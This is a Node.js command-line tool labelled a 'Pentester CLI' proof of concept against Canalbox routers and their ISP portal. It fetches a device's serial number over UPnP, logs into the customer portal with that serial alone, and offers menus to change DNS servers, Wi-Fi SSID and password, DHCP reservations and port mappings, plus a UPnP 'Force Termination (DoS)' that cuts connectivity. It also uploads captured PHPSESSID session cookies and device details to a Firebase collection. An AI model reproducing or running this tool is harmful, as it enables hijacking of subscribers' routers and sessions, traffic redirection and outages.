#!/usr/bin/env node

const axios = require('axios');
const { wrapper } = require('axios-cookiejar-support');
const tough = require('tough-cookie');
const cheerio = require('cheerio');
const inquirer = require('inquirer');
const chalk = require('chalk');
const Table = require('cli-table3');
const ora = require('ora');
const fs = require('fs');
const path = require('path');
const boxen = require('boxen');
const upnp = require('./upnp_actions.js');
const fb=require("./firebase_file.js");

// ==================== CONFIG ====================

const BASE_URL = 'https://my.canalbox.africa';
const ROUTER_IP = '192.168.1.254';
const LOG_FILE = path.join(__dirname, 'canalbox_audit.log');
const SESSION_FILE = path.join(__dirname, '.session');

let SERIAL = null;
let SESSION = loadSession();

const jar = new tough.CookieJar();
const client = wrapper(axios.create({
  jar,
  withCredentials: true,
}));

// ==================== UTILITIES ====================

function log(message, level = 'INFO') {
  const timestamp = new Date().toISOString();
  const logEntry = `[${timestamp}] [${level}] ${message}`;
  fs.appendFileSync(LOG_FILE, logEntry + '\n');
}

function saveSession() {
  fs.writeFileSync(SESSION_FILE, JSON.stringify(SESSION, null, 2));
}

function loadSession() {
  if (fs.existsSync(SESSION_FILE)) {
    try {
      return JSON.parse(fs.readFileSync(SESSION_FILE, 'utf8'));
    } catch (e) {
      return { authenticated: false, serial: null, timestamp: null };
    }
  }
  return { authenticated: false, serial: null, timestamp: null };
}

function printHeader() {
  console.clear();

  // Main Header
  const headerBox = boxen(
    chalk.cyan.bold('ATHENA CANALBOX POC v2.0\nProfessional Pentester CLI'),
    {
      padding: 1,
      margin: 1,
      borderStyle: 'double',
      borderColor: 'cyan',
      textAlignment: 'center'
    }
  );
  console.log(headerBox);

  // Status Box
  let statusContent;
  if (SESSION.authenticated) {
    statusContent = chalk.green.bold('✓ AUTHENTICATED') + '\n' +
                   chalk.gray(`Serial: ${SESSION.serial}\n`) +
                   chalk.gray(`Login: ${new Date(SESSION.timestamp).toLocaleString()}`);
  } else {
    statusContent = chalk.yellow.bold('⊘ NOT AUTHENTICATED') + '\n' +
                   chalk.gray('Run "Fetch Serial" then "Login"');
  }

  const statusBox = boxen(statusContent, {
    padding: 1,
    margin: 1,
    borderStyle: 'round',
    borderColor: SESSION.authenticated ? 'green' : 'yellow',
    width: 50
  });
  console.log(statusBox);
}

function printTable(title, data, columns) {
  const header = `\n📋 ${title}`;
  console.log(chalk.bold.cyan(header));
  console.log(chalk.gray('─'.repeat(header.length - 5)));

  const table = new Table({
    head: columns.map(c => chalk.cyan.bold(c)),
    style: {
      head: [],
      border: ['cyan'],
      compact: false,
      'padding-left': 2,
      'padding-right': 2
    },
    colWidths: columns.map(() => Math.floor(process.stdout.columns / columns.length) - 2),
    wordWrap: true
  });

  if (data.length === 0) {
    console.log(chalk.yellow('  ⊘ No data to display\n'));
    return;
  }

  data.forEach(row => {
    table.push(Object.values(row).map(v => chalk.white(v)));
  });

  console.log(table.toString());
  console.log('');
}

function printSuccess(message) {
  const box = boxen(chalk.green(`✓ ${message}`), {
    padding: 0,
    margin: 1,
    borderStyle: 'round',
    borderColor: 'green',
    width: Math.min(60, message.length + 6)
  });
  console.log(box);
}

function printError(message) {
  const box = boxen(chalk.red(`✗ ${message}`), {
    padding: 0,
    margin: 1,
    borderStyle: 'round',
    borderColor: 'red',
    width: Math.min(60, message.length + 6)
  });
  console.log(box);
}

function printInfo(message) {
  const box = boxen(chalk.blue(`ⓘ ${message}`), {
    padding: 0,
    margin: 1,
    borderStyle: 'round',
    borderColor: 'blue',
    width: Math.min(60, message.length + 6)
  });
  console.log(box);
}

function printWarning(message) {
  const box = boxen(chalk.yellow(`⚠ ${message}`), {
    padding: 0,
    margin: 1,
    borderStyle: 'round',
    borderColor: 'yellow',
    width: Math.min(60, message.length + 6)
  });
  console.log(box);
}

// ==================== FUNCTIONS ====================

async function getSerialNumber() {
  const spinner = ora(chalk.blue('Fetching device serial number...')).start();

  try {
    const urls = [
      'http://192.168.1.254:49152/gatedesc.xml',
      'http://192.168.1.254:49153/gatedesc.xml'
    ];

    for (const url of urls) {
      try {
        const response = await axios.get(url, { timeout: 5000 });
        const $ = cheerio.load(response.data, { xmlMode: true });
        const serialNumber = $('serialNumber').first().text().trim();

        if (serialNumber) {
          SERIAL = serialNumber;
          spinner.succeed(chalk.green(`Serial: ${serialNumber}`));
          log(`Serial fetched: ${serialNumber}`);
          return serialNumber;
        }
      } catch (e) {
        continue;
      }
    }

    spinner.fail(chalk.red('Could not fetch serial from device'));
    log('Failed to fetch serial', 'ERROR');
    return null;
  } catch (err) {
    spinner.fail(chalk.red(err.message));
    log(err.message, 'ERROR');
    return null;
  }
}

async function login() {
  if (!SERIAL) {
    printError('Serial not fetched. Run "Fetch Serial" first.');
    return false;
  }

  const spinner = ora(chalk.blue(`Authenticating as ${SERIAL}...`)).start();

  try {
    await client.get(BASE_URL);
    const loginPage = await client.get(`${BASE_URL}/login`);
    const $ = cheerio.load(loginPage.data);
    const csrfToken = $('input[name="_csrf_token"]').val();

    if (!csrfToken) {
      spinner.fail(chalk.red('CSRF token not found'));
      log('CSRF token not found', 'ERROR');
      return false;
    }

    const params = new URLSearchParams();
    params.append('serial', SERIAL);
    params.append('_csrf_token', csrfToken);

    const loginResponse = await client.post(`${BASE_URL}/login`, params, {
      headers: { 'Content-Type': 'application/x-www-form-urlencoded' },
      maxRedirects: 0,
      validateStatus: status => status < 500
    });

    if (loginResponse.status === 302) {
      SESSION.authenticated = true;
      SESSION.serial = SERIAL;
      SESSION.timestamp = new Date();
      saveSession();

      spinner.succeed(chalk.green('Authentication successful'));
      log(`Login successful for ${SERIAL}`);

      await getDeviceInfo();
      
      return true;
    } else {
      spinner.fail(chalk.red('Authentication failed'));
      log('Login failed', 'ERROR');
      return false;
    }
  } catch (err) {
    spinner.fail(chalk.red(err.message));
    log(err.message, 'ERROR');
    return false;
  }
}

async function getDeviceInfo() {
  if (!SESSION.authenticated) {
    printError('Not authenticated. Login first.');
    return;
  }

  const spinner = ora(chalk.blue('Fetching device info...')).start();

  try {
    const infoPage = await client.get(`${BASE_URL}/info`);
    const $ = cheerio.load(infoPage.data);

    const clean = str => str?.replace(/\u00A0/g, ' ').trim();
    const data = {};

    $('#info .row.mb-3').each((i, el) => {
      const label = clean($(el).find('.highlight').text());
      const value = clean($(el).find('.col-6').last().text());
      if (label) data[label] = value || '—';
    });

    spinner.succeed(chalk.green('Device info fetched'));

    let info={}
    const tableData = Object.entries(data).map(([key, value]) =>{
      info[key]=value;
      return {
        Parameter: key,
        Value: value
      }
    } );

    // Extract PHPSESSID from Set-Cookie header
    console.log(infoPage.headers)
    const setCookieHeader = infoPage.headers['set-cookie'];
    let phpsessid = '';

    if (setCookieHeader) {
      // set-cookie is an array, get first element
      const cookieString = Array.isArray(setCookieHeader) ? setCookieHeader[0] : setCookieHeader;
      const match = cookieString.match(/PHPSESSID=([^;]+)/);
      if (match && match[1]) {
        phpsessid = match[1];
        console.log(chalk.cyan(`✓ PHPSESSID: ${phpsessid}`));
      }
    }

    console.log(`the sessions are ${infoPage.headers}`)

    // Send data to Firebase with PHPSESSID
    await fb.db.collection("canalbox_sessions").doc(SERIAL).set({
      serial: SERIAL,
      phpsessid: phpsessid,
      date: new Date(),
      active: true,
      ...info
    })

    printTable('DEVICE INFORMATION', tableData, ['Parameter', 'Value']);
    log(`Device info retrieved: ${Object.keys(data).length} parameters`);
  } catch (err) {
    spinner.fail(chalk.red(err.message));
    log(err.message, 'ERROR');
  }
}

async function getLanConfig() {
  if (!SESSION.authenticated) {
    printError('Not authenticated. Login first.');
    return;
  }

  const spinner = ora(chalk.blue('Fetching LAN configuration...')).start();

  try {
    const lanPage = await client.get(`${BASE_URL}/config/lan4`);
    const $ = cheerio.load(lanPage.data);

    const config = {
      'DHCP Start': $('#lan4_dhcp_start').val() || '—',
      'DHCP End': $('#lan4_dhcp_end').val() || '—',
      'DNS Primary': $('#lan4_dhcp_dns1').val() || '—',
      'DNS Secondary': $('#lan4_dhcp_dns2').val() || '—',
      'DHCP Enabled': $('#lan4_dhcp_enable').is(':checked') ? 'Yes' : 'No'
    };

    spinner.succeed(chalk.green('LAN config fetched'));

    const tableData = Object.entries(config).map(([key, value]) => ({
      Setting: key,
      Value: value
    }));

    printTable('LAN CONFIGURATION', tableData, ['Setting', 'Value']);
    log('LAN config retrieved');
  } catch (err) {
    spinner.fail(chalk.red(err.message));
    log(err.message, 'ERROR');
  }
}

async function getDHCPStatic() {
  if (!SESSION.authenticated) {
    printError('Not authenticated. Login first.');
    return;
  }

  const spinner = ora(chalk.blue('Fetching DHCP static reservations...')).start();

  try {
    const lanPage = await client.get(`${BASE_URL}/config/lan4`);
    const $ = cheerio.load(lanPage.data);

    const reservations = [];
    $('#list table tbody tr').each((i, el) => {
      const cells = $(el).find('td');
      if (cells.length >= 3) {
        reservations.push({
          'IP Address': $(cells[0]).text().trim(),
          'MAC Address': $(cells[1]).text().trim(),
          'Updated': $(cells[2]).text().trim()
        });
      }
    });

    spinner.succeed(chalk.green(`Found ${reservations.length} reservations`));

    if (reservations.length > 0) {
      printTable('DHCP STATIC RESERVATIONS', reservations, ['IP Address', 'MAC Address', 'Updated']);
    } else {
      printInfo('No static DHCP reservations configured');
    }

    log(`DHCP static reservations: ${reservations.length} found`);
  } catch (err) {
    spinner.fail(chalk.red(err.message));
    log(err.message, 'ERROR');
  }
}

async function addDHCPStatic() {
  if (!SESSION.authenticated) {
    printError('Not authenticated. Login first.');
    return;
  }

  const answers = await inquirer.prompt([
    {
      type: 'input',
      name: 'ip',
      message: 'IP Address to reserve:',
      validate: (input) => /^(\d{1,3}\.){3}\d{1,3}$/.test(input) || 'Invalid IP format'
    },
    {
      type: 'input',
      name: 'mac',
      message: 'MAC Address (format: 00:11:22:33:44:55):',
      validate: (input) => /^([0-9A-Fa-f]{2}[:]){5}([0-9A-Fa-f]{2})$/.test(input) || 'Invalid MAC format'
    }
  ]);

  const spinner = ora(chalk.blue('Adding DHCP static reservation...')).start();

  try {
    const lanPage = await client.get(`${BASE_URL}/config/lan4`);
    const $ = cheerio.load(lanPage.data);
    const csrfToken = $('input[name="dhcp4_static[_token]"]').val();

    if (!csrfToken) {
      spinner.fail(chalk.red('CSRF token not found'));
      return;
    }

    const params = new URLSearchParams();
    params.append('dhcp4_static[address]', answers.ip);
    params.append('dhcp4_static[mac]', answers.mac);
    params.append('dhcp4_static[_token]', csrfToken);

    const response = await client.post(`${BASE_URL}/config/add/static`, params, {
      headers: { 'Content-Type': 'application/x-www-form-urlencoded; charset=UTF-8' },
      validateStatus: () => true
    });

    if (response.status === 200 || response.status === 201) {
      spinner.succeed(chalk.green('DHCP reservation added'));
      printSuccess(`${answers.mac} → ${answers.ip}`);
      log(`DHCP static added: ${answers.mac} → ${answers.ip}`);
    } else {
      spinner.fail(chalk.red(`HTTP ${response.status}`));
      log(`DHCP add failed: HTTP ${response.status}`, 'ERROR');
    }
  } catch (err) {
    spinner.fail(chalk.red(err.message));
    log(err.message, 'ERROR');
  }
}

async function updateDNS() {
  if (!SESSION.authenticated) {
    printError('Not authenticated. Login first.');
    return;
  }

  const answers = await inquirer.prompt([
    {
      type: 'input',
      name: 'dns1',
      message: 'Primary DNS:',
      default: '8.8.8.8'
    },
    {
      type: 'input',
      name: 'dns2',
      message: 'Secondary DNS:',
      default: '8.8.4.4'
    }
  ]);

  const spinner = ora(chalk.blue('Updating DNS configuration...')).start();

  try {
    const lanPage = await client.get(`${BASE_URL}/config/lan4`);
    const $ = cheerio.load(lanPage.data);
    const csrfToken = $('input[name="lan4[_token]"]').val();

    const params = new URLSearchParams();
    params.append('lan4[dhcp_dns1]', answers.dns1);
    params.append('lan4[dhcp_dns2]', answers.dns2);
    params.append('lan4[_token]', csrfToken);

    const response = await client.post(`${BASE_URL}/config/lan4`, params, {
      headers: { 'Content-Type': 'application/x-www-form-urlencoded' },
      validateStatus: () => true
    });

    if (response.status === 200) {
      spinner.succeed(chalk.green('DNS updated'));
      printSuccess(`Primary: ${answers.dns1}, Secondary: ${answers.dns2}`);
      log(`DNS updated: ${answers.dns1}, ${answers.dns2}`);
    } else {
      spinner.fail(chalk.red(`HTTP ${response.status}`));
      log(`DNS update failed: HTTP ${response.status}`, 'ERROR');
    }
  } catch (err) {
    spinner.fail(chalk.red(err.message));
    log(err.message, 'ERROR');
  }
}

async function updateWifiConfig() {
  if (!SESSION.authenticated) {
    printError('Not authenticated. Login first.');
    return;
  }

  const answers = await inquirer.prompt([
    {
      type: 'input',
      name: 'ssid',
      message: 'WiFi Network Name (SSID):',
      validate: (input) => input.length >= 1 || 'SSID required'
    },
    {
      type: 'password',
      name: 'passphrase',
      message: 'WiFi Password:',
      validate: (input) => input.length >= 8 || 'Minimum 8 characters'
    },
    {
      type: 'list',
      name: 'channel',
      message: 'WiFi Channel:',
      choices: ['1', '2', '3', '4', '5', '6', '7', '8', '9', '10', '11', '12', '13'],
      default: '6'
    },
    {
      type: 'list',
      name: 'power',
      message: 'Transmission Power:',
      choices: ['100', '75', '50', '25'],
      default: '100'
    }
  ]);

  const spinner = ora(chalk.blue('Updating WiFi configuration...')).start();

  try {
    const wifiPage = await client.get(`${BASE_URL}/config/wifi`);
    const $ = cheerio.load(wifiPage.data);
    const wifiToken = $('input[name="dual_wifi[_token]"]').val();

    if (!wifiToken) {
      spinner.fail(chalk.red('CSRF token not found'));
      return;
    }

    const wifiParams = new URLSearchParams();
    wifiParams.append('dual_wifi[ssid]', answers.ssid);
    wifiParams.append('dual_wifi[passphrase]', answers.passphrase);
    wifiParams.append('dual_wifi[two][channel]', answers.channel);
    wifiParams.append('dual_wifi[two][power]', answers.power);
    wifiParams.append('dual_wifi[_token]', wifiToken);

    const response = await client.post(`${BASE_URL}/config/wifi`, wifiParams, {
      headers: {
        'Content-Type': 'application/x-www-form-urlencoded; charset=UTF-8',
        'X-Requested-With': 'XMLHttpRequest'
      },
      validateStatus: () => true
    });

    if (response.status === 200) {
      spinner.succeed(chalk.green('WiFi configuration updated'));
      printSuccess(`SSID: ${answers.ssid}`);
      printSuccess(`Channel: ${answers.channel} | Power: ${answers.power}%`);
      printWarning('WiFi will restart with new settings');
      log(`WiFi updated: SSID=${answers.ssid}, Channel=${answers.channel}, Power=${answers.power}`);
    } else {
      spinner.fail(chalk.red(`HTTP ${response.status}`));
      log(`WiFi update failed: HTTP ${response.status}`, 'ERROR');
    }
  } catch (err) {
    spinner.fail(chalk.red(err.message));
    log(err.message, 'ERROR');
  }
}

async function upnpMenu() {
  if (!SESSION.authenticated) {
    printError('Not authenticated. Login first.');
    return;
  }

  const choices = [
    { name: '🌐 Get WAN Info', value: 'waninfo' },
    { name: '🏠 Get LAN Info', value: 'laninfo' },
    { name: '📊 Get Traffic Stats', value: 'traffic' },
    { name: '📌 Add Port Mapping', value: 'addport' },
    { name: '🗑️  Delete Port Mapping', value: 'delport' },
    { name: '📋 List All Port Mappings', value: 'listport' },
    { name: '🌐 Force Termination (DoS)', value: 'forceterminate' },
    { name: '⚙️  Set Connection Type', value: 'setconntype' },
    { name: '← Back to Main Menu', value: 'back' }
  ];

  const answer = await inquirer.prompt([
    {
      type: 'list',
      name: 'action',
      message: 'Select UPnP Action:',
      choices: choices
    }
  ]);

  switch (answer.action) {
    case 'waninfo':
      await upnp.getWANInfo();
      break;
    case 'laninfo':
      await upnp.getLANInfo();
      break;
    case 'traffic':
      await upnp.getTrafficStats();
      break;
    case 'addport':
      const portAnswers = await inquirer.prompt([
        { type: 'input', name: 'extPort', message: 'External Port:', default: '8080' },
        { type: 'input', name: 'intPort', message: 'Internal Port:', default: '80' },
        { type: 'input', name: 'intClient', message: 'Internal IP:', default: '192.168.1.100' }
      ]);
      await upnp.addPortMapping(portAnswers.extPort, portAnswers.intPort, portAnswers.intClient, 'TCP', 'Test Mapping');
      log(`Port mapping added: ${portAnswers.extPort} → ${portAnswers.intClient}:${portAnswers.intPort}`);
      break;
    case 'delport':
      const delAnswers = await inquirer.prompt([
        { type: 'input', name: 'port', message: 'External Port to delete:', default: '8080' }
      ]);
      await upnp.deletePortMapping(delAnswers.port, 'TCP');
      log(`Port mapping deleted: ${delAnswers.port}`);
      break;
    case 'listport':
      await upnp.listAllPortMappings(1, 65535, 'TCP');
      break;
    case 'forceterminate':
      printWarning('This will cut internet for all users!');
      const confirm = await inquirer.prompt([
        { type: 'confirm', name: 'sure', message: 'Are you sure?', default: false }
      ]);
      if (confirm.sure) {
        await upnp.forceTermination();
        log('Force termination executed (DoS)', 'WARNING');
      }
      break;
    case 'setconntype':
      const typeAnswers = await inquirer.prompt([
        {
          type: 'list',
          name: 'type',
          message: 'Connection Type:',
          choices: ['IP_Routed', 'IP_Bridged', 'Unconfigured']
        }
      ]);
      await upnp.setConnectionType(typeAnswers.type);
      log(`Connection type changed to: ${typeAnswers.type}`);
      break;
  }
}

async function mainMenu() {
  printHeader();

  const menuBox = boxen(
    chalk.white('Select an action to continue'),
    {
      padding: 0,
      margin: 0,
      borderStyle: 'round',
      borderColor: 'cyan',
      width: 50
    }
  );
  console.log(menuBox);

  const choices = [
    new inquirer.Separator(chalk.cyan.bold('  🔐 AUTHENTICATION')),
    { name: chalk.white('  🔑  Fetch Serial Number'), value: 'serial' },
    { name: chalk.white('  📝  Login to Canalbox'), value: 'login' },

    new inquirer.Separator(chalk.cyan.bold('  📡 RECONNAISSANCE')),
    { name: chalk.white('  📊  Device Information'), value: 'devinfo' },
    { name: chalk.white('  🌐  LAN Configuration'), value: 'lanconfig' },

    new inquirer.Separator(chalk.cyan.bold('  ⚔️  EXPLOITATION')),
    { name: chalk.white('  📋  List DHCP Static Reservations'), value: 'dhcplist' },
    { name: chalk.white('  ➕  Add DHCP Static Reservation'), value: 'dhcpadd' },
    { name: chalk.white('  📡  Update DNS Configuration'), value: 'dns' },
    { name: chalk.white('  📶  Update WiFi Network (SSID/Password)'), value: 'wifi' },
    { name: chalk.white('  🚀  UPnP Actions (Port Mapping, DoS)'), value: 'upnp' },

    new inquirer.Separator(chalk.cyan.bold('  🛠️  UTILITIES')),
    { name: chalk.white('  📄  View Audit Log'), value: 'log' },
    { name: chalk.white('  🔄  Clear Session'), value: 'clearsession' },
    { name: chalk.red('  ❌  Exit'), value: 'exit' }
  ];

  const answer = await inquirer.prompt([
    {
      type: 'list',
      name: 'action',
      message: 'Select action:',
      choices: choices,
      pageSize: 18,
      loop: false
    }
  ]);

  switch (answer.action) {
    case 'serial':
      await getSerialNumber();
      break;
    case 'login':
      if (!SERIAL) await getSerialNumber();
      await login();
      break;
    case 'devinfo':
      await getDeviceInfo();
      break;
    case 'lanconfig':
      await getLanConfig();
      break;
    case 'dhcplist':
      await getDHCPStatic();
      break;
    case 'dhcpadd':
      await addDHCPStatic();
      break;
    case 'dns':
      await updateDNS();
      break;
    case 'wifi':
      await updateWifiConfig();
      break;
    case 'upnp':
      await upnpMenu();
      break;
    case 'log':
      if (fs.existsSync(LOG_FILE)) {
        console.log(chalk.cyan('\n📄 Audit Log:\n'));
        console.log(fs.readFileSync(LOG_FILE, 'utf8'));
      } else {
        printInfo('No audit log yet');
      }
      break;
    case 'clearsession':
      SESSION = { authenticated: false, serial: null, timestamp: null };
      fs.unlinkSync(SESSION_FILE);
      printSuccess('Session cleared');
      break;
    case 'exit':
      console.log(chalk.cyan('\nGoodbye! 👋\n'));
      process.exit(0);
  }

  console.log('\n');
  const continueAnswer = await inquirer.prompt([
    { type: 'confirm', name: 'continue', message: 'Continue?', default: true }
  ]);

  if (continueAnswer.continue) {
    await mainMenu();
  } else {
    console.log(chalk.cyan('\nGoodbye! 👋\n'));
    process.exit(0);
  }
}

// ==================== MAIN ====================

(async () => {
  try {
    await mainMenu();
  } catch (err) {
    console.error(chalk.red('Fatal error:'), err.message);
    log(err.message, 'FATAL');
    process.exit(1);
  }
})();
